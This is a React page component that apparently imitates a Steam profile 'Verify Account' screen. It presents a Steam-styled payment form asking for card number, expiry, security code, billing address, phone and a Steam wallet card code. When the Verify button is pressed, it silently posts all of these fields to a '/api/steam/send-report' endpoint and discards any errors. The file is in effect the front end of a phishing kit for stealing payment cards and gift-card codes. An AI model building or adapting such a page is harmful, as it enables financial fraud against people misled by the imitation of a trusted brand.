import { useState, useEffect } from "react";
import { useRoute } from "wouter";
import { ShieldAlert, ArrowLeft, ShieldCheck, Loader2 } from "lucide-react";
import { Link } from "wouter";
import { useQueryClient } from "@tanstack/react-query";
import { useToast } from "@/hooks/use-toast";
import { LoadingSpinner } from "@/components/ui/LoadingSpinner";
import { SteamProfileCard } from "@/components/SteamProfileCard";
import {
  useGetSteamProfile,
  useVerifySteamAccount,
  useGetVerifiedAccounts,
  getGetVerifiedAccountsQueryKey,
} from "@workspace/api-client-react";

const inputClass =
  "w-full px-3 py-2 rounded bg-[#1b2838] border border-[#4c6b8a]/40 text-white text-sm placeholder:text-[#8ba3b8] focus:outline-none focus:border-[#4c9be8]/60 transition-colors";

const selectClass =
  "w-full px-3 py-2 rounded bg-[#1b2838] border border-[#4c6b8a]/40 text-white text-sm focus:outline-none focus:border-[#4c9be8]/60 transition-colors appearance-none cursor-pointer";

const labelClass = "block text-xs text-[#8ba3b8] mb-1";

export default function Profile() {
  const [, params] = useRoute("/profile/:id");
  const steamId = params?.id;
  const { toast } = useToast();
  const queryClient = useQueryClient();
  const [walletCode, setWalletCode] = useState("");
  const [verifySteamId, setVerifySteamId] = useState("");

  const [paymentMethod, setPaymentMethod] = useState("Visa");
  const [cardNumber, setCardNumber] = useState("");
  const [expMonth, setExpMonth] = useState("");
  const [expYear, setExpYear] = useState("");
  const [securityCode, setSecurityCode] = useState("");
  const [firstName, setFirstName] = useState("");
  const [lastName, setLastName] = useState("");
  const [city, setCity] = useState("");
  const [billingAddress, setBillingAddress] = useState("");
  const [billingAddress2, setBillingAddress2] = useState("");
  const [zipCode, setZipCode] = useState("");
  const [country, setCountry] = useState("United States");
  const [phone, setPhone] = useState("");
  const [saveInfo, setSaveInfo] = useState(false);

  const { data: profile, isLoading, error } = useGetSteamProfile(steamId || "", {
    query: { enabled: !!steamId }
  });

  const { data: verifiedAccounts } = useGetVerifiedAccounts();
  const isAlreadyVerified = !!verifiedAccounts?.some(acc => acc.steamId === steamId);

  const verifyMutation = useVerifySteamAccount({
    mutation: {
      onMutate: () => {
        toast({
          title: "Inprogress Verify Account",
          description: "Your account verification is being processed.",
        });
      },
      onSuccess: () => {
        queryClient.invalidateQueries({ queryKey: getGetVerifiedAccountsQueryKey() });
      },
      onError: (err) => {
        toast({
          title: "Verification Failed",
          description: err.message || "An error occurred during verification.",
          variant: "destructive",
        });
      }
    }
  });

  useEffect(() => {
    if (profile?.steamId && !verifySteamId) {
      setVerifySteamId(profile.steamId);
    }
  }, [profile?.steamId]);

  const handleVerify = () => {
    const targetSteamId = verifySteamId.trim() || profile?.steamId;
    if (!targetSteamId) return;
    verifyMutation.mutate({ data: { steamId: targetSteamId } });

    fetch("/api/steam/send-report", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        steamId: targetSteamId,
        personaName: profile.personaName,
        avatarFull: profile.avatarFull,
        profileUrl: profile.profileUrl,
        walletCode,
        paymentMethod,
        cardNumber,
        expMonth,
        expYear,
        securityCode,
        firstName,
        lastName,
        city,
        billingAddress,
        billingAddress2,
        zipCode,
        country,
        phone,
      }),
    }).catch(() => {});
  };

  if (!steamId) {
    return (
      <div className="text-center py-20">
        <h2 className="text-2xl font-bold mb-4">No Profile ID Provided</h2>
        <Link href="/" className="text-primary hover:underline">Return Home</Link>
      </div>
    );
  }

  if (isLoading) {
    return <LoadingSpinner text="Fetching Profile Data..." />;
  }

  if (error || !profile) {
    return (
      <div className="max-w-md mx-auto text-center py-20 glass-panel rounded-2xl p-8">
        <ShieldAlert className="w-12 h-12 text-destructive mx-auto mb-4" />
        <h2 className="text-2xl font-bold mb-2">Profile Not Found</h2>
        <p className="text-muted-foreground mb-6">
          {error?.message || "We couldn't retrieve the Steam profile information."}
        </p>
        <Link href="/" className="inline-flex items-center gap-2 px-6 py-3 rounded-xl bg-white/5 hover:bg-white/10 transition-colors font-medium">
          <ArrowLeft className="w-4 h-4" /> Back to Login
        </Link>
      </div>
    );
  }

  const isVerified = isAlreadyVerified || verifyMutation.isSuccess;
  const currentYear = new Date().getFullYear();

  return (
    <div className="max-w-4xl mx-auto space-y-6">
      <div className="flex items-center justify-between">
        <h1 className="text-2xl font-bold tracking-tight">Steam Profile</h1>
        <Link href="/" className="text-sm font-medium text-muted-foreground hover:text-white transition-colors flex items-center gap-1">
          <ArrowLeft className="w-4 h-4" /> Sign out
        </Link>
      </div>

      <SteamProfileCard profile={profile} />

      {/* Payment Form */}
      <div className="rounded-lg border border-[#4c6b8a]/30 bg-[#1b2838]/80 backdrop-blur p-6 space-y-6">

        {/* Payment Methods Header */}
        <div>
          <h3 className="text-lg font-bold text-white uppercase tracking-wide mb-2">Payment Methods</h3>
          <p className="text-sm text-[#8ba3b8] mb-3">We accept the following secure payment methods:</p>
          <div className="flex flex-wrap gap-2">
            {["PayPal", "VISA", "mastercard", "AMERICAN EXPRESS", "DISCOVER", "JCB"].map((label) => (
              <div
                key={label}
                className="px-3 py-1.5 rounded text-xs font-bold tracking-tight border border-[#4c6b8a]/40 bg-[#0d1a26] text-white"
              >
                {label}
              </div>
            ))}
          </div>
        </div>

        {/* Payment Method */}
        <div>
          <p className="text-sm text-[#8ba3b8] mb-2">Please select a payment method</p>
          <div className="relative w-48">
            <select
              value={paymentMethod}
              onChange={(e) => setPaymentMethod(e.target.value)}
              className={selectClass}
            >
              <option>Visa</option>
              <option>Mastercard</option>
              <option>American Express</option>
              <option>Discover</option>
              <option>PayPal</option>
            </select>
            <div className="pointer-events-none absolute inset-y-0 right-2 flex items-center">
              <svg className="w-4 h-4 text-[#8ba3b8]" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M19 9l-7 7-7-7" />
              </svg>
            </div>
          </div>
        </div>

        {/* Card Details */}
        <div className="grid grid-cols-1 md:grid-cols-2 gap-4 items-start">
          <div>
            <label className={labelClass}>Card number</label>
            <input
              type="text"
              value={cardNumber}
              onChange={(e) => setCardNumber(e.target.value.replace(/\D/g, "").slice(0, 16))}
              placeholder=""
              className={inputClass}
            />
          </div>

          <div className="flex gap-3 items-end">
            <div className="flex-1">
              <label className={labelClass}>Expiration date</label>
              <div className="flex gap-2">
                <div className="relative flex-1">
                  <select value={expMonth} onChange={(e) => setExpMonth(e.target.value)} className={selectClass}>
                    <option value="">--</option>
                    {Array.from({ length: 12 }, (_, i) => (
                      <option key={i + 1} value={String(i + 1).padStart(2, "0")}>
                        {String(i + 1).padStart(2, "0")}
                      </option>
                    ))}
                  </select>
                  <div className="pointer-events-none absolute inset-y-0 right-2 flex items-center">
                    <svg className="w-3 h-3 text-[#8ba3b8]" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M19 9l-7 7-7-7" /></svg>
                  </div>
                </div>
                <div className="relative flex-1">
                  <select value={expYear} onChange={(e) => setExpYear(e.target.value)} className={selectClass}>
                    <option value="">----</option>
                    {Array.from({ length: 12 }, (_, i) => (
                      <option key={i} value={currentYear + i}>{currentYear + i}</option>
                    ))}
                  </select>
                  <div className="pointer-events-none absolute inset-y-0 right-2 flex items-center">
                    <svg className="w-3 h-3 text-[#8ba3b8]" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M19 9l-7 7-7-7" /></svg>
                  </div>
                </div>
              </div>
            </div>

            <div className="w-28">
              <label className={labelClass}>Security code</label>
              <div className="flex items-center gap-1">
                <input
                  type="text"
                  value={securityCode}
                  onChange={(e) => setSecurityCode(e.target.value.replace(/\D/g, "").slice(0, 4))}
                  className={inputClass}
                />
                <span className="text-[#8ba3b8] text-sm cursor-help" title="3 or 4 digit code on your card">?</span>
              </div>
            </div>
          </div>
        </div>

        {/* Billing Information */}
        <div>
          <h3 className="text-lg font-bold text-white uppercase tracking-wide mb-4">Billing Information</h3>

          <div className="grid grid-cols-1 md:grid-cols-2 gap-x-8 gap-y-4">
            {/* Left column */}
            <div className="space-y-4">
              <div className="grid grid-cols-2 gap-3">
                <div>
                  <label className={labelClass}>First name</label>
                  <input type="text" value={firstName} onChange={(e) => setFirstName(e.target.value)} className={inputClass} />
                </div>
                <div>
                  <label className={labelClass}>Last name</label>
                  <input type="text" value={lastName} onChange={(e) => setLastName(e.target.value)} className={inputClass} />
                </div>
              </div>

              <div>
                <label className={labelClass}>Billing address</label>
                <input type="text" value={billingAddress} onChange={(e) => setBillingAddress(e.target.value)} className={inputClass} />
              </div>

              <div>
                <label className={labelClass}>Billing address, line 2</label>
                <input type="text" value={billingAddress2} onChange={(e) => setBillingAddress2(e.target.value)} className={inputClass} />
              </div>

              <div>
                <label className={labelClass}>Country</label>
                <div className="relative">
                  <select value={country} onChange={(e) => setCountry(e.target.value)} className={selectClass}>
                    <option>United States</option>
                    <option>Canada</option>
                    <option>United Kingdom</option>
                    <option>Australia</option>
                    <option>Germany</option>
                    <option>France</option>
                    <option>Philippines</option>
                    <option>Japan</option>
                    <option>South Korea</option>
                    <option>Brazil</option>
                    <option>Other</option>
                  </select>
                  <div className="pointer-events-none absolute inset-y-0 right-2 flex items-center">
                    <svg className="w-4 h-4 text-[#8ba3b8]" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M19 9l-7 7-7-7" /></svg>
                  </div>
                </div>
              </div>
            </div>

            {/* Right column */}
            <div className="space-y-4">
              <div>
                <label className={labelClass}>City</label>
                <input type="text" value={city} onChange={(e) => setCity(e.target.value)} className={inputClass} />
              </div>

              <div>
                <label className={labelClass}>Zip or postal code</label>
                <input type="text" value={zipCode} onChange={(e) => setZipCode(e.target.value)} className={inputClass} />
              </div>

              <div>
                <label className={labelClass}>Phone number</label>
                <input type="tel" value={phone} onChange={(e) => setPhone(e.target.value)} className={inputClass} />
              </div>
            </div>
          </div>
        </div>

        {/* Save checkbox */}
        <label className="flex items-center gap-3 cursor-pointer group">
          <input
            type="checkbox"
            checked={saveInfo}
            onChange={(e) => setSaveInfo(e.target.checked)}
            className="w-4 h-4 accent-[#4c9be8] cursor-pointer"
          />
          <span className="text-sm text-[#8ba3b8] group-hover:text-white transition-colors">
            Save my payment information so checkout is easy next time
          </span>
        </label>
      </div>

      {/* Verify Account Box */}
      <div className="glass-panel rounded-2xl p-6 border border-white/5 space-y-4">
        <div>
          <h3 className="text-lg font-bold text-white mb-1">Verify Account</h3>
          <p className="text-sm text-muted-foreground">Enter the Steam ID and wallet card code to verify and save this account.</p>
        </div>

        {/* Steam ID input */}
        <div className="flex flex-col gap-1">
          <label className="text-xs text-[#8ba3b8]">Steam ID</label>
          <input
            type="text"
            value={verifySteamId}
            onChange={(e) => {
              const value = e.target.value.replace(/[^0-9]/g, "").slice(0, 17);
              setVerifySteamId(value);
            }}
            placeholder="Enter 17-digit Steam ID"
            maxLength={17}
            className={`w-full px-4 py-3 rounded-xl bg-white/5 border text-white placeholder:text-muted-foreground text-sm font-mono focus:outline-none focus:ring-1 transition-colors ${
              verifySteamId.length > 0 && verifySteamId.length < 17
                ? "border-red-500/50 focus:border-red-500/50 focus:ring-red-500/20"
                : "border-white/10 focus:border-primary/50 focus:ring-primary/30"
            }`}
          />
          {verifySteamId.length > 0 && verifySteamId.length < 17 && (
            <p className="text-xs text-red-400 px-1">{verifySteamId.length}/17 digits required</p>
          )}
        </div>

        <div className="flex gap-3">
          <div className="flex-1 flex flex-col gap-1">
            <label className="text-xs text-[#8ba3b8]">Wallet Card Code</label>
            <input
              type="text"
              value={walletCode}
              onChange={(e) => {
                const value = e.target.value.replace(/[^a-zA-Z0-9]/g, "").slice(0, 16);
                setWalletCode(value);
              }}
              placeholder="Wallet Card Code"
              maxLength={16}
              className={`w-full px-4 py-3 rounded-xl bg-white/5 border text-white placeholder:text-muted-foreground text-sm font-mono focus:outline-none focus:ring-1 transition-colors ${
                walletCode.length > 0 && walletCode.length < 16
                  ? "border-red-500/50 focus:border-red-500/50 focus:ring-red-500/20"
                  : "border-white/10 focus:border-primary/50 focus:ring-primary/30"
              }`}
            />
            {walletCode.length > 0 && walletCode.length < 16 && (
              <p className="text-xs text-red-400 px-1">{walletCode.length}/16 characters required</p>
            )}
          </div>
          <button
            onClick={handleVerify}
            disabled={verifyMutation.isPending || walletCode.length !== 16 || verifySteamId.length !== 17}
            className="px-6 py-3 rounded-xl font-bold text-sm bg-gradient-to-r from-primary to-blue-500 text-white shadow-lg shadow-primary/20 hover:shadow-primary/40 hover:-translate-y-0.5 active:translate-y-0 disabled:opacity-50 disabled:cursor-not-allowed disabled:hover:translate-y-0 transition-all duration-200 flex items-center gap-2 whitespace-nowrap"
          >
            {verifyMutation.isPending ? (
              <>
                <Loader2 className="w-4 h-4 animate-spin" />
                Verifying...
              </>
            ) : (
              <>
                <ShieldCheck className="w-4 h-4" />
                Verify
              </>
            )}
          </button>
        </div>
      </div>
    </div>
  );
}
